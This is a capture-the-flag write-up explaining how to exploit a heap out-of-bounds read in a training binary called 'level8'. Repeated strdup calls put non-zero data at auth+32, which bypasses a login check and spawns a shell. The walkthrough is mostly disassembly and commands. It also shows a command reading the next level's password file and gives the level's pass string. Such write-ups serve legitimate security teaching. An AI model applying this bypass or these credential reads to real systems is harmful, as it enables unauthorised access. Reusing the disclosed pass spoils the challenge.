# Intro

This guide describes the process used to exploit a heap logic vulnerability in the `level8` executable. The vulnerability is caused by improper validation of heap memory offsets when checking authentication status.

The objective is to manipulate the heap layout so the program incorrectly interprets non-zero string data as a valid authentication flag, ultimately triggering `system("/bin/sh")`.

# Exploit

The `level8` binary contains a heap-based logic flaw involving two global pointers:

- `auth` (located at `0x8049aac`)
- `service` (located at `0x8049ab0`)

The exploit abuses heap allocation behavior to place controlled heap data exactly where the program expects an authentication flag.

Because the program checks memory outside the allocated bounds of the `auth` structure, it becomes possible to:

- manipulate adjacent heap chunks
- influence authentication logic
- bypass access control
- trigger shell execution

---

# Type of Exploit

## Heap Logic Vulnerability

The vulnerability is caused by improper memory assumptions during authentication checks.

The program allocates only 4 bytes for the `auth` structure. However, during login, the binary accesses memory at `auth + 32`. This means the program reads outside the originally allocated heap chunk.

Because heap allocations are sequential, later heap allocations can occupy this memory region, allowing the attacker to control the value read by the login check.

---

# Step by step

## Step 0 – Execute the Binary

Start the binary normally:

```bash
./level8
```

Initial output:

```text
(nil), (nil)
```

This indicates that both global pointers are initially unset.

---

## Step 1 – Disassemble and Identify the Vulnerability

Let's start with the read-only data segment:

```bash
objdump -s -j .rodata ./level8
```

that gives us:

```bash
./level8:     file format elf32-i386

Contents of section .rodata:
 8048808 03000000 01000200 25702c20 2570200a  ........%p, %p .
 8048818 00617574 68200072 65736574 00736572  .auth .reset.ser
 8048828 76696365 006c6f67 696e002f 62696e2f  vice.login./bin/
 8048838 73680050 61737377 6f72643a 0a00      sh.Password:.. 
```

We can see already the possibility to spawn a `shell`, but also the strings `auth ` (with an additional space character in the end), `reset`, `service` and `login` are worth a closer look. 

Before exploiting, we need to find the flaw in the binary's logic. We can do this by examining the disassembly.

Command:

```bash
objdump -d level8
```

The code can be mapped into the following sections:

| Assembly | Section
-- | --
0x80485bb–0x804863d | auth
0x8048642–0x8048673 | reset
0x8048678–0x80486b0 | service
0x80486b5–0x8048727 | login
0x8048575–0x80485ae |loop + printf + fgets

### Action

By analyzing the `main` function, we observe a discrepancy between how much memory is allocated for `auth ` versus how much is checked later. 

First, we find the allocation for `auth `:
```asm
 80485e4: c7 04 24 04 00 00 00  movl   $0x4,(%esp)         ; Prepare argument: 4 bytes
 80485eb: e8 80 fe ff ff        call   8048470 <malloc@plt>; Call malloc(4)
 80485f0: a3 ac 9a 04 08        mov    %eax,0x8049aac      ; Store result in global 'auth'
```

Then, we scan down to the `login` routine and find how this pointer is used:
```asm
 80486e2: a1 ac 9a 04 08        mov    0x8049aac,%eax      ; Load 'auth' pointer into EAX
 80486e7: 8b 40 20              mov    0x20(%eax),%eax     ; Read 4 bytes at (auth + 32)
```

### Result

The vulnerability is exposed: `malloc(4)` only secures 4 bytes on the heap, but the program reads `0x20` (32) bytes past the start of the `auth` pointer. This Out-Of-Bounds read means it will evaluate whatever happens to be residing in the adjacent heap chunk.

---

## Step 2 – Identify the Goal and Execution Path

Continuing to look at the disassembly from `objdump -d`, we need to find the win condition and what constraints stand in our way.

### Action

Just below the out-of-bounds read in the `login` routine, we see the ultimate goal: a call to `system()`.

```asm
 80486ea: 85 c0                 test   %eax,%eax           ; Is the value read at auth+32 zero?
 80486ec: 74 11                 je     80486ff             ; If it IS zero, jump away (failure)
 80486ee: c7 04 24 33 88 04 08  movl   $0x8048833,(%esp)   ; Load pointer to "/bin/sh" string
 80486f5: e8 86 fd ff ff        call   8048480 <system@plt>; Execute shell!
```

### Result

To reach `call 8048480 <system@plt>`, we must prevent the `je` (jump if equal) instruction from taking the branch. The preceding `test %eax,%eax` checks the value pulled from `auth + 32`. If the value is `0`, it jumps to the failure path. Therefore, our execution path requires manipulating the heap so that the memory at `auth + 32` contains *any non-zero value*.

---

## Step 3 – Allocate `auth `

Command:

```bash
auth 
```
*(Note: You **must** include a trailing space after "auth" (e.g., `auth ` or `auth admin`). The binary explicitly compares 5 bytes: `"auth "`. If you just type `auth` and press Enter, the 5th byte becomes a newline (`\n`), the comparison fails, and the allocation will not occur.)*

### Action

When the input matches `"auth "`, the program allocates a 4-byte chunk and sets up the pointer. 

**Disassembly:**
```asm
 80485e4: c7 04 24 04 00 00 00  movl   $0x4,(%esp)         ; Prepare argument: 4 bytes
 80485eb: e8 80 fe ff ff        call   8048470 <malloc@plt>; Call malloc(4)
 80485f0: a3 ac 9a 04 08        mov    %eax,0x8049aac      ; Store result in global 'auth'
 80485fa: c7 00 00 00 00 00     movl   $0x0,(%eax)         ; Zero out the allocated 4 bytes
 ...
 804863d: e8 1e fe ff ff        call   8048460 <strcpy@plt>; strcpy(auth, input + 5)
```

**Pseudo C:**
```c
if (strncmp(input, "auth ", 5) == 0) { // Note the 5-byte check including the space
    auth = malloc(4);
    *auth = 0; 
    strcpy(auth, input + 5); 
}
```

### Result

A small heap chunk is allocated.

Example:

```text
0x804a008, (nil)
```

The `auth` pointer now references a valid heap allocation.

---

## Step 4 – Allocate First `service`

Command:

```bash
service
```

### Action

When the input matches `"servic"`, the program duplicates the string.

**Disassembly:**
```asm
 80486a1: 8d 44 24 20           lea    0x20(%esp),%eax     ; Load input buffer
 80486a5: 83 c0 07              add    $0x7,%eax           ; Advance pointer by 7
 80486ab: e8 80 fd ff ff        call   8048430 <strdup@plt>; Call strdup
 80486b0: a3 b0 9a 04 08        mov    %eax,0x8049ab0      ; Store result in global 'service'
```

**Pseudo C:**
```c
if (strncmp(input, "service", 6) == 0) { 
    service = strdup(input + 7);
}
```

### Result

A new heap chunk is allocated after `auth`.

Example:

```text
0x804a008, 0x804a018
```

The heap begins to expand sequentially.

---

## Step 5 – Shift the Heap Layout

Command:

```bash
service
```
*(Note: Just make sure you type in `servic` to match the comparison and any other character afterwards (`servicX`), as otherwise the copied character after `servic` will be a `\0`. So `strdup()` will allocate enough memeory but it doesn't copy enough non-zero characters to pass the shell spawn check later in `login`)*

### Action

Another heap allocation is created through `strdup()`.

### Result

The newly allocated chunk lands exactly 32 bytes after `auth`.

Example:

```text
0x804a008, 0x804a028
```

This is the critical step.

Because the login routine checks memory at `auth + 0x20` (32 bytes past `auth`), the user data space of this second `strdup` allocation now occupies the exact memory location used as the authentication flag. 

---

## Step 6 – Trigger Authentication Bypass

Command:

```bash
login
```

### Action

The program blindly reads an offset of 32 from the `auth` pointer without checking if that memory was part of the original 4-byte allocation.

**Disassembly:**
```asm
 80486e2: a1 ac 9a 04 08        mov    0x8049aac,%eax      ; Load 'auth' pointer into EAX
 80486e7: 8b 40 20              mov    0x20(%eax),%eax     ; Read 4 bytes at (auth + 32)
 80486ea: 85 c0                 test   %eax,%eax           ; Is the value zero?
 80486ec: 74 11                 je     80486ff             ; If it IS zero, jump to failure
 80486ee: c7 04 24 33 88 04 08  movl   $0x8048833,(%esp)   ; Load "/bin/sh" string
 80486f5: e8 86 fd ff ff        call   8048480 <system@plt>; Execute shell!
```

**Pseudo C:**
```c
if (strncmp(input, "login", 5) == 0) {
    // Reads a 32-bit integer located 32 bytes past the start of auth
    if (auth[8] != 0) {  // auth[8] assuming auth is an int32 pointer
        system("/bin/sh");
    } else {
        printf("Password:\n"); 
    }
}
```

### Result

The check evaluates the string data stored at `0x804a028` (which contains the `\n` character from your `fgets` input on the second `service` command). Since a newline character `0x0a` is non-zero, the authentication check succeeds.

The program executes:

```c
system("/bin/sh");
```

---

## Step 7 – Retrieve the Password

After successful execution, the password may be retrieved as instructed in the subject.

Example:

```bash
cat /home/user/level9/.pass
```

The password should then be recorded for use in the next level.

---

# String Comparison Assembly

The binary uses `repz cmpsb` for command parsing and string comparison.

## Register Usage

| Register | Purpose |
|---|---|
| `ESI` | User input buffer |
| `EDI` | Hardcoded command string |
| `ECX` | Number of bytes to compare |

## Behavior

```asm
repz cmpsb
```

The instruction compares bytes sequentially until:

- all bytes match
- or a mismatch occurs

If all compared bytes match, the Zero Flag (`ZF`) is set, indicating a successful command match.

This mechanism is used to detect commands such as `auth `, `reset`, `service`, and `login`.

---

# Summary Cheat Sheet

| Command | Action | Purpose |
|---|---|---|
| `auth ` | `malloc(4)` | Creates base heap allocation *(requires trailing space!)* |
| `reset` | `free(auth)` | Clears authentication pointer |
| `service [str]` | `strdup(str)` | Manipulates heap layout |
| `login` | Check `auth + 32` | Triggers shell if string data is non-zero |

---

# Why This Works

The exploit works because the program incorrectly assumes that an authentication flag exists 32 bytes after the `auth` allocation, even though only 4 bytes were allocated. By carefully manipulating heap allocations using repeated `service` commands, the attacker places non-zero string data (from their input) exactly at the memory location checked during login. Since the program only checks whether the value is non-zero, the authentication condition succeeds and execution reaches `system("/bin/sh")`.

# Pass

```text
c542e581c5ba5162a85f767996e3247ed619ef6c6f7b76a59435545dc6259f8a
```
